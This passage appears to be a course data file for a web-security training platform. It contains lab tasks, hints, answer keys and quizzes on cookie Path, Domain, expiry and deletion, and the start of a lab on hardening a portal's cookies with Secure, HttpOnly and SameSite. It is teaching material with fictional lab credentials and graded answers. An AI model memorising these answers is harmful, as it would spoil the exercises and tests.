`/show`",type:"simulated_state",condition:"gotcookie(https://bakery.harbourline.lab/oven/show, oven) && nocookie(https://bakery.harbourline.lab/show, oven)",see:{t:"Which pages get it?",id:"s-which-pages-get-it"},near:[{k:"if",cond:"cook(oven, path == /)",html:"The path is <code>/</code>, so all pages get it. Bake it with <code>Path=/oven</code>."},{k:"if",cond:"gotcookie(https://bakery.harbourline.lab/oven/show, oven)",html:"<code>/oven/show</code> gets it. Now open <code>/show</code> and compare."},{k:"if",cond:"cook(oven)",html:"The cookie is ready. Open <code>https://bakery.harbourline.lab/oven/show</code>."}],hints:["<code>oven=hot; Path=/oven</code>","Then use the links at the bottom of the page: first <code>/oven/show</code>, then <code>/show</code>.","The first page lists <code>oven</code>, the second one does not. Try <code>/ovenware/show</code>, too."],learnHtml:"The page <code>/show</code> tells which cookies arrived at the server. It exists in several folders. So you can see for each folder if the browser sent the cookie or kept it.",answer:{steps:["The first page lists <code>oven</code>, the second one does not.","Try <code>/ovenware/show</code>, too."]},titleHtml:"Bake <code>oven=hot</code>, only for the pages under <code>/oven</code>. Prove it: open <code>/oven/show</code>, and open <code>/show</code>"},{id:"default",title:"Open the page `/oven/`, and bake `tray=2` there **without** any `Path`. Which path does the browser give it?",type:"answer_submitted",prompt:"Path",accept:["/oven","Path=/oven"],see:{t:"Which pages get it?",id:"s-which-pages-get-it"},near:[{k:"ans",v:"/",html:"That is the path if you bake on the start page. Use the form on <code>https://bakery.harbourline.lab/oven/</code>."},{k:"ans",v:"/oven/bake",html:"This is the whole address of the page. The browser takes only the folder."}],hints:["Open <code>https://bakery.harbourline.lab/oven/</code>. The form there is sent to <code>/oven/bake</code>.","Bake <code>tray=2</code>. Then look into the column <code>Path</code>.","It is the folder without the last part: <strong>/oven</strong>."],learnHtml:"Many people forget the path. The browser does not complain, it takes the folder of the page that sent the cookie. This time the form stands in a folder.",answer:{v:"/oven"},titleHtml:"Open the page <code>/oven/</code>, and bake <code>tray=2</code> there <strong>without</strong> any <code>Path</code>. Which path does the browser give it?"},{id:"host",title:"Bake `sign=open`, so that `window.bakery.harbourline.lab` gets it, too. Prove it with its page `/show`",type:"simulated_state",condition:"gotcookie(https://window.bakery.harbourline.lab/, sign)",see:{t:"Which hosts get it?",id:"s-which-hosts-get-it"},near:[{k:"if",cond:"refusedLike(/domain=\\.?window/i)",html:"A host cannot set a cookie for a host below it only. Take the name that both have: <code>bakery.harbourline.lab</code>."},{k:"if",cond:"cook(sign, hostOnly == true)",html:"It has no <code>Domain</code>, so only one host gets it. Bake it again with <code>Domain=bakery.harbourline.lab</code>."},{k:"if",cond:"cook(sign)",html:"The cookie is wide enough. Now open <code>https://window.bakery.harbourline.lab/show</code>."}],hints:["You need the attribute <code>Domain</code>.","<code>Domain=bakery.harbourline.lab</code>. This is the name that both hosts share.","<code>sign=open; Path=/; Domain=bakery.harbourline.lab</code>, then open <code>https://window.bakery.harbourline.lab/show</code>."],learnHtml:"This was the question of Martin. The shop window is another host: <code>window.</code> stands in front. A normal cookie stays with exactly the host that sent it. You have to widen it.",answer:{steps:["<code>sign=open; Path=/; Domain=bakery.harbourline.lab</code>, then open <code>https://window.bakery.harbourline.lab/show</code>."]},titleHtml:"Bake <code>sign=open</code>, so that <code>window.bakery.harbourline.lab</code> gets it, too. Prove it with its page <code>/show</code>"},{id:"foreign",title:"Try to bake a cookie for somebody else: `Domain=sea-kitchen.example`. Find the reason of the browser in the panel `Network`, tab `Cookies`",type:"simulated_state",condition:"refusedLike(/domain=\\.?sea-kitchen\\.example/i)",see:{t:"When the browser says no",id:"s-when-the-browser-says-no"},near:[{k:"if",cond:"sentLike(/POST https:\\/\\/bakery\\S+ 200/)",html:"Write the attribute exactly so: <code>x=1; Domain=sea-kitchen.example</code>."}],hints:["<code>x=1; Domain=sea-kitchen.example</code>","Then <code>DevTools</code>, <code>Network</code>. Click the request <code>bake</code>, and choose the tab <code>Cookies</code>.","It says: Refused, <code>Domain=sea-kitchen.example</code> does not belong to <code>bakery.harbourline.lab</code>."],learnHtml:"If this worked, every site could write cookies for your bank. The page of the bakery looks as always, because the server does not know that its cookie was thrown away. Only the browser tells you.",answer:{steps:["It says: Refused, <code>Domain=sea-kitchen.example</code> does not belong to <code>bakery.harbourline.lab</code>."]},titleHtml:"Try to bake a cookie for somebody else: <code>Domain=sea-kitchen.example</code>. Find the reason of the browser in the panel <code>Network</code>, tab <code>Cookies</code>"},{id:"ending",title:"Now greedy: try to bake one for **every** site that ends in `.lab`",type:"simulated_state",condition:"refusedLike(/domain=\\.?lab\\b.*public ending/i)",see:{t:"When the browser says no",id:"s-when-the-browser-says-no"},near:[{k:"if",cond:"refusedLike(/domain=/i)",html:"One name is refused. Now try the ending alone: <code>Domain=lab</code>."}],hints:["The same idea, with a shorter name.","<code>x=1; Domain=lab</code>","Bake it, and read the reason in <code>Network</code>, tab <code>Cookies</code>."],learnHtml:"<code>bakery.harbourline.lab</code> really ends in <code>lab</code>. By the simple rule it would fit. But then the cookie would go to thousands of strangers. So the browsers keep a list of endings that nobody owns alone.",answer:{steps:["Bake it, and read the reason in <code>Network</code>, tab <code>Cookies</code>."]},titleHtml:"Now greedy: try to bake one for <strong>every</strong> site that ends in <code>.lab</code>"},{id:"remove",title:"Delete the cookie `sign` again, not in the DevTools, but with a line from the server",detail:"The first try usually fails. Compare all columns",type:"simulated_state",condition:"!cook(sign) && rawLike(/\\nset-cookie: ?sign=[^\\n]*(max-age=(0|-)|expires=)/i)",after:"host",see:{t:"Deleting a cookie",id:"s-deleting-a-cookie"},near:[{k:"if",cond:"dev.cookiegone == sign",html:"You deleted it in the DevTools. A server cannot do that. Bake <code>sign</code> again with its <code>Domain</code>, and then send the line that ends it."},{k:"if",cond:"rawLike(/\\nset-cookie",html:"?sign=[^\\n]*max-age=0/i): The line was right, but the cookie has a <code>Domain</code>. Without the same <code>Domain</code> it is another cookie."}],hints:["Look at the line <code>sign</code> in the DevTools. Which <code>Domain</code> and which <code>Path</code> does it have?","The line needs <code>Max-Age=0</code>, and the same <code>Domain</code> and <code>Path</code> as before.","<code>sign=; Path=/; Domain=bakery.harbourline.lab; Max-Age=0</code>"],learnHtml:"A server cannot reach into the browser. It can only send the same cookie with an end in the past. Same means: name, domain and path. If one of them is missing, you bake a second cookie, and the old one stays.",answer:{steps:["<code>sign=; Path=/; Domain=bakery.harbourline.lab; Max-Age=0</code>"]},titleHtml:"Delete the cookie <code>sign</code> again, not in the DevTools, but with a line from the server",detailHtml:"The first try usually fails. Compare all columns"}],flags:[],quiz:[{id:"q1",prompt:"A cookie has the line `cart=7; Path=/shop`. Which address gets it?",options:["https://quay.example/","https://quay.example/shopping","https://quay.example/help/shop","https://quay.example/shop/cart"],correct:3,explanation:"The path must be the same, or continue with a slash. `/shopping` only begins with the same letters, so it does not count.",promptHtml:"A cookie has the line <code>cart=7; Path=/shop</code>. Which address gets it?",optionsHtml:['<a href="https://quay.example/" target="_blank" rel="noopener noreferrer">https://quay.example/</a>','<a href="https://quay.example/shopping" target="_blank" rel="noopener noreferrer">https://quay.example/shopping</a>','<a href="https://quay.example/help/shop" target="_blank" rel="noopener noreferrer">https://quay.example/help/shop</a>','<a href="https://quay.example/shop/cart" target="_blank" rel="noopener noreferrer">https://quay.example/shop/cart</a>'],explHtml:"The path must be the same, or continue with a slash. <code>/shopping</code> only begins with the same letters, so it does not count."},{id:"q2",prompt:"`www.quay.example` sends `id=5; Path=/` without `Domain`. Who gets the cookie?",options:["www.quay.example and the hosts below it","All hosts that end in quay.example","Only quay.example","Only www.quay.example"],correct:3,explanation:"Without `Domain` it is a host-only cookie. This is the safest choice. With a `Domain`, all hosts below that name get it as well.",promptHtml:"<code>www.quay.example</code> sends <code>id=5; Path=/</code> without <code>Domain</code>. Who gets the cookie?",optionsHtml:['<a href="http://www.quay.example" target="_blank" rel="noopener noreferrer">www.quay.example</a> and the hosts below it',"All hosts that end in quay.example","Only quay.example",'Only <a href="http://www.quay.example" target="_blank" rel="noopener noreferrer">www.quay.example</a>'],explHtml:"Without <code>Domain</code> it is a host-only cookie. This is the safest choice. With a <code>Domain</code>, all hosts below that name get it as well."},{id:"q3",prompt:"Why does no browser accept `Domain=co.uk`?",options:["Because British sites need a special permission for cookies","Because thousands of strangers share this ending","Because co.uk has no server of its own","Because the name is too short for a cookie"],correct:1,explanation:"Such a cookie would go to all British companies with this ending. Browsers know these endings from the Public Suffix List.",promptHtml:"Why does no browser accept <code>Domain=co.uk</code>?",optionsHtml:["Because British sites need a special permission for cookies","Because thousands of strangers share this ending","Because co.uk has no server of its own","Because the name is too short for a cookie"],explHtml:"Such a cookie would go to all British companies with this ending. Browsers know these endings from the Public Suffix List."},{id:"q4",prompt:"The server wants to delete `id`, which was set with `Domain=quay.example; Path=/`. Which line works?",options:["`id=deleted; Path=/; Domain=quay.example; Secure`","`id=; Path=/; Domain=quay.example; Max-Age=0`","`Delete-Cookie: id; Domain=quay.example; Path=/`","`id=; Max-Age=0`"],correct:1,explanation:"There is no command for deleting. You set the same cookie again, with an end in the past. Name, domain and path must be the same, otherwise you make a second cookie.",promptHtml:"The server wants to delete <code>id</code>, which was set with <code>Domain=quay.example; Path=/</code>. Which line works?",optionsHtml:["<code>id=deleted; Path=/; Domain=quay.example; Secure</code>","<code>id=; Path=/; Domain=quay.example; Max-Age=0</code>","<code>Delete-Cookie: id; Domain=quay.example; Path=/</code>","<code>id=; Max-Age=0</code>"],explHtml:"There is no command for deleting. You set the same cookie again, with an end in the past. Name, domain and path must be the same, otherwise you make a second cookie."},{id:"q5",prompt:"Is `Path` a protection against other pages of the same site?",options:["Yes, if the path is long enough","No, it only decides when the cookie is sent","No, because each cookie has the path /","Yes, the browser checks it for each script"],correct:1,explanation:"A page of the same origin can open the other path in a frame and read its cookies. RFC 6265 says it clearly: do not rely on Path for security.",promptHtml:"Is <code>Path</code> a protection against other pages of the same site?",optionsHtml:["Yes, if the path is long enough","No, it only decides when the cookie is sent","No, because each cookie has the path /","Yes, the browser checks it for each script"],explHtml:"A page of the same origin can open the other path in a frame and read its cookies. RFC 6265 says it clearly: do not rely on Path for security."}],groups:[{title:"How long?",checks:["first","session","gone","maxage","clock","both","limit"]},{title:"Which pages, which hosts?",checks:["path","default","host"]},{title:"What the browser refuses",checks:["foreign","ending","remove"]}],walk:`<ol>
<li>Write <code>colour=blue; Path=/</code> into the field, and press <code>Bake it</code>.</li>
<li><code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>. Read the column <code>Expires / Max-Age</code>.</li>
<li>Menu of Tidebrowser, <code>Close and reopen the browser</code>.</li>
<li><code>theme=dark; Path=/; Max-Age=3600</code></li>
<li>In <code>Storage</code>, press <code>+1 hour</code>, or <code>+10 min</code> more than six times.</li>
<li>Bake the line from the task. Read the date in <code>Expires / Max-Age</code>.</li>
<li><code>forever=1; Path=/; Max-Age=315360000</code>. Compare the date with today.</li>
<li><code>oven=hot; Path=/oven</code>. Then follow the links at the bottom of the page.</li>
<li>Open <code>https://bakery.harbourline.lab/oven/</code>. Bake <code>tray=2</code>. Read the column <code>Path</code>.</li>
<li><code>sign=open; Path=/; Domain=bakery.harbourline.lab</code>. Then open the page of the window.</li>
<li><code>x=1; Domain=sea-kitchen.example</code>. Then <code>Network</code>, the request <code>bake</code>, <code>Cookies</code>.</li>
<li><code>x=1; Domain=lab</code></li>
<li><code>sign=; Path=/; Domain=bakery.harbourline.lab; Max-Age=0</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a <code>Set-Cookie</code> line is built</li>
<li>How long a cookie lives: session, <code>Max-Age</code>, <code>Expires</code></li>
<li>Which pages and which hosts get it: <code>Path</code> and <code>Domain</code></li>
<li>How to see why a browser refused a cookie</li>
<li>How to delete a cookie from the server</li>
</ul>
<h2 id="s-one-line-many-rules">One line, many rules</h2>
<pre><code>Set-Cookie: sign=open; Domain=bakery.harbourline.lab; Path=/; Max-Age=3600; Secure; HttpOnly; SameSite=Lax
</code></pre>
<p>First the name, a <code>=</code>, and the value. Behind it, separated by semicolons, the <strong>attributes</strong>. Their order does not matter, and big or small letters do not matter either. The browser ignores a word that it does not know. So a spelling mistake makes no noise. It only makes your rule disappear.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Attribute</th>
<th>Question</th>
<th>Lab</th>
</tr>
</thead>
<tbody><tr>
<td><code>Max-Age</code>, <code>Expires</code></td>
<td>How long?</td>
<td>This one</td>
</tr>
<tr>
<td><code>Path</code></td>
<td>Which pages?</td>
<td>This one</td>
</tr>
<tr>
<td><code>Domain</code></td>
<td>Which hosts?</td>
<td>This one</td>
</tr>
<tr>
<td><code>Secure</code>, <code>HttpOnly</code>, <code>SameSite</code></td>
<td>Who may see it, and when?</td>
<td>The next one</td>
</tr>
<tr>
<td><code>Partitioned</code></td>
<td>A separate jar for every site around it</td>
<td>&quot;Third-party cookies&quot;</td>
</tr>
</tbody></table></div>
<p>A name may not contain spaces, <code>=</code>, <code>;</code> or <code>,</code>. A value should not contain spaces, commas, semicolons, quotes or letters such as &quot;é&quot;. Programs encode such values, for example with percent signs.</p>
<h2 id="s-how-long-does-it-live">How long does it live?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>In the line</th>
<th>The cookie ends</th>
</tr>
</thead>
<tbody><tr>
<td>Nothing</td>
<td>When the browser is closed. The DevTools say <code>Session</code></td>
</tr>
<tr>
<td><code>Max-Age=3600</code></td>
<td>After 3600 seconds</td>
</tr>
<tr>
<td><code>Max-Age=0</code></td>
<td>At once</td>
</tr>
<tr>
<td><code>Expires=Wed, 18 Nov 2026 12:00:00 GMT</code></td>
<td>At this moment, always in GMT</td>
</tr>
<tr>
<td>Both</td>
<td><strong><code>Max-Age</code> wins</strong></td>
</tr>
</tbody></table></div>
<p><code>Max-Age</code> is easier, because you do not have to calculate a date, and it does not matter if the clock of the visitor is wrong.</p>
<p>There is an upper limit: <strong>400 days</strong>. If you ask for more, the browser cuts it down. The new standard recommends this limit, and Chrome has had it since 2022. Safari is stricter with cookies that a script sets: seven days. At each visit a site may set the cookie again, and then the time begins from the start.</p>
<p>&quot;Session cookie&quot; is a word with two meanings. Here it means: a cookie without an end date. Later you will meet the cookie that holds the number of your session. That one can have an end date or not.</p>
<h2 id="s-which-pages-get-it">Which pages get it?</h2>
<p><code>Path=/oven</code> means: the page <code>/oven</code>, and everything under <code>/oven/</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Address</th>
<th>Does it get the cookie?</th>
</tr>
</thead>
<tbody><tr>
<td><code>/oven</code></td>
<td>Yes</td>
</tr>
<tr>
<td><code>/oven/show</code></td>
<td>Yes</td>
</tr>
<tr>
<td><code>/ovenware/show</code></td>
<td>No. It must continue with a slash</td>
</tr>
<tr>
<td><code>/show</code></td>
<td>No</td>
</tr>
</tbody></table></div>
<p>Without <code>Path</code>, the browser takes the folder of the page that set the cookie. If <code>/oven/bake</code> sets it, the path is <code>/oven</code>. This surprises many people: the cookie seems to be lost on the start page. So write <code>Path=/</code>, unless you have a reason.</p>
<p><code>Path</code> is <strong>no protection</strong>. Pages of the same site can still get at the cookies of each other. It only saves traffic and keeps things tidy.</p>
<h2 id="s-which-hosts-get-it">Which hosts get it?</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>In the line, sent by <code>bakery.harbourline.lab</code></th>
<th>Who gets it</th>
</tr>
</thead>
<tbody><tr>
<td>No <code>Domain</code></td>
<td>Only <code>bakery.harbourline.lab</code>, exactly this host</td>
</tr>
<tr>
<td><code>Domain=bakery.harbourline.lab</code></td>
<td>This host, and all hosts below it, such as <code>window.bakery.harbourline.lab</code></td>
</tr>
<tr>
<td><code>Domain=harbourline.lab</code></td>
<td>All hosts of the company</td>
</tr>
<tr>
<td><code>Domain=window.bakery.harbourline.lab</code></td>
<td>Refused. A host may name itself or a parent, not a child</td>
</tr>
<tr>
<td><code>Domain=sea-kitchen.example</code></td>
<td>Refused. This belongs to somebody else</td>
</tr>
<tr>
<td><code>Domain=lab</code></td>
<td>Refused. This is an ending that many owners share</td>
</tr>
</tbody></table></div>
<p>Look at the first two lines. Writing the own name into <code>Domain</code> makes the cookie <strong>wider</strong>, not narrower. In the DevTools you see it at the dot in front: <code>.bakery.harbourline.lab</code>.</p>
<p>For the last line the browsers have a list, the <strong>Public Suffix List</strong>. It knows that <code>co.uk</code>, <code>com.au</code> or <code>github.io</code> are not one owner.</p>
<p>A wide cookie is a risk. Every host under this name can read it and overwrite it, also the forgotten test server of the marketing team. Leave <code>Domain</code> out if you can.</p>
<p>Cookies do not care about the port. <code>https://bakery.harbourline.lab:8443</code> gets the same cookies.</p>
<h2 id="s-when-the-browser-says-no">When the browser says no</h2>
<p>The server never hears whether its cookie was accepted. Look on the side of the browser:</p>
<ol>
<li><code>DevTools</code>, <code>Network</code>. Click the request that brought the cookie.</li>
<li>The tab <code>Cookies</code> shows each <code>Set-Cookie</code> line. A refused one has the reason next to it.</li>
</ol>
<p>In Chrome, the reason is a small yellow triangle in the same tab. In Firefox, it is a message in the console.</p>
<h2 id="s-deleting-a-cookie">Deleting a cookie</h2>
<p>There is no command for it. The server sends the same cookie once more, with an end in the past:</p>
<pre><code>Set-Cookie: sign=; Domain=bakery.harbourline.lab; Path=/; Max-Age=0
</code></pre>
<p>A cookie is known by three things together: <strong>name, domain and path</strong>. If one of them is different, the browser sees another cookie. Then you have two of the same name, and both are sent. This is one of the most common mistakes when a sign-out does not work.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie" target="_blank" rel="noopener noreferrer">Set-Cookie, MDN</a></li>
<li><a href="https://datatracker.ietf.org/doc/draft-ietf-httpbis-rfc6265bis/" target="_blank" rel="noopener noreferrer">6265bis, the draft of the new cookie standard</a></li>
<li><a href="https://publicsuffix.org/" target="_blank" rel="noopener noreferrer">The Public Suffix List</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"03-cookie-protection",title:"Secure, HttpOnly and SameSite",summary:"The cookie of the staff portal travels in plain text, every script can read it, and nobody has thought about other sites. Change one setting after the other, and watch each time what the browser does differently.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["cookies","secure","httponly","samesite","prefixes","django","hardening"],objectives:["Say what each protective attribute prevents","Choose between Strict Lax and None","Use the prefixes __Host- and __Secure-","Change the settings of a service and prove the effect"],standards:{rfc:["RFC 6265","draft-ietf-httpbis-rfc6265bis"],cwe:["CWE-614","CWE-1004","CWE-1275"],owasp:["A02:2025"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"bridge01",ip:"10.20.4.60"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Paige: is our portal safe?",body:"Bridge is our staff portal, bridge.harbourline.lab. Somebody asked me if its cookie is protected, and I had no answer. You are on bridge01, the sudo password is shellschool. The settings are in /srv/bridge/settings.py. For tests, use the account mary with the password Lantern-Quay-7.",icon:"tide"},web:{sites:[{use:"bridge",settings:{SESSION_COOKIE_SECURE:!1,SESSION_COOKIE_HTTPONLY:!1,SESSION_COOKIE_SAMESITE:!1},show:["SESSION_COOKIE_NAME","SESSION_COOKIE_SECURE","SESSION_COOKIE_HTTPONLY","SESSION_COOKIE_SAMESITE","SESSION_COOKIE_DOMAIN","SESSION_COOKIE_AGE"]},"gifts"],start:"https://bridge.harbourline.lab/login"}},checks:[{id:"look",title:"Sign in with curl, and look at the headers: `curl -i -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login`. Which is the only attribute of the cookie?",type:"answer_submitted",prompt:"Name",accept:["Path","Path=/"],see:{t:"Why this one cookie matters",id:"s-why-this-one-cookie-matters"},near:[{k:"ans",v:"bridge_sid",html:"This is the name of the cookie. What stands behind the semicolon?"},{k:"ans",v:"httponly",html:"It should be there, but it is not. Read the line again."},{k:"ans",v:"secure",html:"That would be nice. Look at the end of the line."}],hints:["Run the command from the task. The line begins with <code>set-cookie</code>.","Behind the long value stands a semicolon, and then one single attribute.","It is <strong>Path</strong>. No Secure, no HttpOnly, no SameSite."],learnHtml:"Begin with a look at the line that the portal sends today. The value is long and random, which is good. But behind it, there is almost nothing. Each missing word is a door that stands open.",answer:{v:"Path"},titleHtml:"Sign in with curl, and look at the headers: <code>curl -i -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://bridge.harbourline.lab/login</code>. Which is the only attribute of the cookie?"},{id:"plain",title:"Sign in as mary in Tidebrowser. Then open the portal with `http://` instead of `https://`. The cookie travels **unencrypted**",type:"simulated_state",condition:"gotcookie(http://bridge.harbourline.lab, bridge_sid)",see:{t:"Secure: only over https",id:"s-secure-only-over-https"},near:[{k:"if",cond:"cook(bridge_sid)",html:"You have the cookie. Now open <code>http://bridge.harbourline.lab/</code>, without the s."},{k:"if",cond:"sentLike(/POST https?:\\/\\/bridge\\S+\\/login 401/)",html:"The password was wrong. It is <code>Lantern-Quay-7</code>, with big letters and hyphens."}],hints:["First sign in at <code>https://bridge.harbourline.lab/login</code>: <code>mary</code>, <code>Lantern-Quay-7</code>.","Then type <code>http://bridge.harbourline.lab/</code> into the address bar.","In <code>DevTools</code>, <code>Network</code>, you see the cookie in the request over http."],learnHtml:"One letter less in the address, and your cookie crosses the network in plain text. The person at the next table in the cafe could read it. The portal cannot prevent it. The cookie must carry the rule.",answer:{steps:["In <code>DevTools</code>, <code>Network</code>, you see the cookie in the request over http."]},titleHtml:"Sign in as mary in Tidebrowser. Then open the portal with <code>http://</code> instead of <code>https://</code>. The cookie travels <strong>unencrypted</strong>"},{id:"script",title:"Type `document.cookie` into the console of the DevTools. Every script on this page could do the same",type:"simulated_state",condition:"console.result ~ /bridge_sid=/",see:{t:"HttpOnly: not for scripts",id:"s-httponly-not-for-scripts"},near:[{k:"if",cond:"console.ran ~ /document\\.cookie/",html:"The answer has no <code>bridge_sid</code>. Are you on a page of the portal, and signed in?"},{k:"if",cond:"dev.con",html:"Good, this is the console. Type <code>document.cookie</code>."}],hints:["<code>DevTools</code>, <code>Console</code>. The line for typing is at the bottom.","Type <code>document.cookie</code> and press Enter.","You must be on a page of the portal, and signed in."],learnHtml:"The console runs JavaScript inside the page. So it can do exactly what a script of an attacker could do. A script would not show the cookie. It would send it home.",answer:{steps:["You must be on a page of the portal, and signed in."]},titleHtml:"Type <code>document.cookie</code> into the console of the DevTools. Every script on this page could do the same"},{id:"secure",title:"First repair, in `/srv/bridge/settings.py`: the cookie goes only over https. Restart the service `bridge`",type:"simulated_state",condition:"setting(bridge, SESSION_COOKIE_SECURE == True)",see:{t:"Changing the settings of the portal",id:"s-changing-the-settings-of-the-portal"},near:[{k:"if",cond:'has(/srv/bridge/settings.py, /^SESSION_COOKIE_SECURE\\s*=\\s*(true|TRUE|yes|on|1|"True")/m)',html:"Python writes it <code>True</code>, with one big letter and without quotes."},{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_COOKIE_SECURE\\s*=\\s*True/m)",html:"The file is right. Now restart the service: <code>sudo systemctl restart bridge</code>."},{k:"prog",name:"systemctl"}],hints:["<code>sudo nano /srv/bridge/settings.py</code>. Change <code>False</code> into <code>True</code> in the line <code>SESSION_COOKIE_SECURE</code>.","Save with Ctrl+O and Enter, leave with Ctrl+X. Then <code>sudo systemctl restart bridge</code>.","Or in one line: <code>sudo sed -i &#39;s/^SESSION_COOKIE_SECURE.*/SESSION_COOKIE_SECURE = True/&#39; /srv/bridge/settings.py</code>"],learnHtml:"The settings stand in one file. The service reads it only when it starts. So a change without a restart does nothing, and this has cost many people an evening.",answer:{cmds:["sudo sed -i 's/^SESSION_COOKIE_SECURE.*/SESSION_COOKIE_SECURE = True/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"First repair, in <code>/srv/bridge/settings.py</code>: the cookie goes only over https. Restart the service <code>bridge</code>"},{id:"safe",title:"Open `https://bridge.harbourline.lab/login` and sign in again, so that you get a new cookie. Then open the portal with `http://` once more: this time the cookie stays at home",type:"simulated_state",condition:"cook(bridge_sid, secure == true) && sincenot(secure, http://bridge.harbourline.lab, bridge_sid)",see:{t:"Secure: only over https",id:"s-secure-only-over-https"},near:[{k:"if",cond:"refusedLike(/bridge_sid.*Secure/i)",html:"You signed in over http, so the browser refused the cookie. Use <code>https://bridge.harbourline.lab/login</code>."},{k:"if",cond:"cook(bridge_sid, secure == true)",html:"The new cookie is safe. Now open the address with <code>http://</code>."},{k:"if",cond:"cook(bridge_sid)",html:"This is still the old cookie. Sign in again over https."}],hints:["Open <code>https://bridge.harbourline.lab/login</code>, with the s, and sign in.","In <code>Storage</code>, the column <code>Secure</code> has a tick now.","Then open <code>http://bridge.harbourline.lab/</code>. The portal does not know you there. This is what we want."],learnHtml:"The old cookie still has the old rules. You need a new one, and you must get it over https, because a page over http cannot set it. Then try the unencrypted address again.",answer:{steps:["Then open <code>http://bridge.harbourline.lab/</code>.","The portal does not know you there.","This is what we want."]},titleHtml:"Open <code>https://bridge.harbourline.lab/login</code> and sign in again, so that you get a new cookie. Then open the portal with <code>http://</code> once more: this time the cookie stays at home"},{id:"httponly",title:"Second repair: scripts must not read it. Change the setting, restart, and sign in again over https",type:"simulated_state",condition:"setting(bridge, SESSION_COOKIE_HTTPONLY == True) && cook(bridge_sid, httpOnly == true)",see:{t:"HttpOnly: not for scripts",id:"s-httponly-not-for-scripts"},near:[{k:"if",cond:"setting(bridge, SESSION_COOKIE_HTTPONLY == True)",html:"The service is ready. Now sign in again, so that you get a cookie with the new rule."},{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_COOKIE_HTTPONLY\\s*=\\s*True/m)",html:"The file is right. Restart the service."}],hints:["The setting is <code>SESSION_COOKIE_HTTPONLY</code>.","<code>sudo sed -i &#39;s/^SESSION_COOKIE_HTTPONLY.*/SESSION_COOKIE_HTTPONLY = True/&#39; /srv/bridge/settings.py</code>, then <code>sudo systemctl restart bridge</code>.","Then sign in again at <code>https://bridge.harbourline.lab/login</code>."],learnHtml:"The same three steps once more: change, restart, sign in. After this, the browser still sends the cookie with each request, but it does not show it to any script.",answer:{cmds:["sudo sed -i 's/^SESSION_COOKIE_HTTPONLY.*/SESSION_COOKIE_HTTPONLY = True/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"Second repair: scripts must not read it. Change the setting, restart, and sign in again over https"},{id:"blind",title:"Ask for `document.cookie` in the console again",type:"simulated_state",condition:'console.result ~ /^""$/',after:"httponly",see:{t:"HttpOnly: not for scripts",id:"s-httponly-not-for-scripts"},near:[{k:"if",cond:"console.result ~ /bridge_sid/",html:"It is still readable. Is the tick in the column <code>HttpOnly</code>? If not, sign in again."}],hints:["You must be on a page of the portal, and signed in.","Console: <code>document.cookie</code>","The answer is <code>&quot;&quot;</code>, two quotes with nothing between them."],learnHtml:"Ask the same question as before. The cookie is there, the table in <code>Storage</code> shows it. But the script gets an empty text.",answer:{steps:["The answer is <code>&quot;&quot;</code>, two quotes with nothing between them."]},titleHtml:"Ask for <code>document.cookie</code> in the console again"},{id:"default",title:"Open `https://gifts.example/`, the page of a stranger. It asks our portal for your badge. In `Network`, look at the `Cookies` of `badge.svg`. The cookie has no SameSite. As which value does the browser treat it?",type:"answer_submitted",prompt:"Value",accept:["Lax","SameSite=Lax"],see:{t:"SameSite: who started the request?",id:"s-samesite-who-started-the-request"},near:[{k:"ans",v:"none",html:"That would send it. Read the reason under <code>Not sent</code>."},{k:"ans",v:"strict",html:"Near. There is a value between None and Strict."}],hints:["Open <code>https://gifts.example/</code>. The badge says <code>nobody</code>.","<code>DevTools</code>, <code>Network</code>, click <code>badge.svg</code>, then the tab <code>Cookies</code>. Read the part <code>Not sent</code>.","A cookie without SameSite counts as <strong>Lax</strong>."],learnHtml:"Now a page of a stranger. It contains a picture that comes from our portal. Your browser loads it, and the portal would put your name on it, if your cookie came along. The browser holds it back, although nobody told it to.",answer:{v:"Lax"},titleHtml:"Open <code>https://gifts.example/</code>, the page of a stranger. It asks our portal for your badge. In <code>Network</code>, look at the <code>Cookies</code> of <code>badge.svg</code>. The cookie has no SameSite. As which value does the browser treat it?"},{id:"none",title:'See why this is good: set `SESSION_COOKIE_SAMESITE` to `"None"`, restart, sign in again. Then open the page of the stranger',type:"simulated_state",condition:"sinceRawLike(httponly, /^GET \\/badge\\.svg [\\s\\S]*referer: ?https:\\/\\/gifts\\.example\\/[\\s\\S]*\\ncookie: ?[^\\n]*bridge_sid=/i)",see:{t:"SameSite: who started the request?",id:"s-samesite-who-started-the-request"},near:[{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_COOKIE_SAMESITE\\s*=\\s*None/m)",html:"Without quotes it means: write nothing. You need <code>&quot;None&quot;</code>."},{k:"if",cond:"cook(bridge_sid, sameSite == None)",html:"The cookie is ready. Now open <code>https://gifts.example/</code>."},{k:"if",cond:"setting(bridge, SESSION_COOKIE_SAMESITE == None)",html:"The service is ready. Sign in again to get the new cookie."}],hints:["<code>SESSION_COOKIE_SAMESITE = &quot;None&quot;</code>, with quotes. Then restart.","Sign in again at <code>https://bridge.harbourline.lab/login</code>.","Then open <code>https://gifts.example/</code>. The badge has your name."],learnHtml:"Some old settings files say None, because a payment page needed it once. See what it means: the stranger&#39;s page shows your name. It could also send forms, and the portal would think that they come from you.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_SAMESITE.*/SESSION_COOKIE_SAMESITE = "None"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"See why this is good: set <code>SESSION_COOKIE_SAMESITE</code> to <code>&quot;None&quot;</code>, restart, sign in again. Then open the page of the 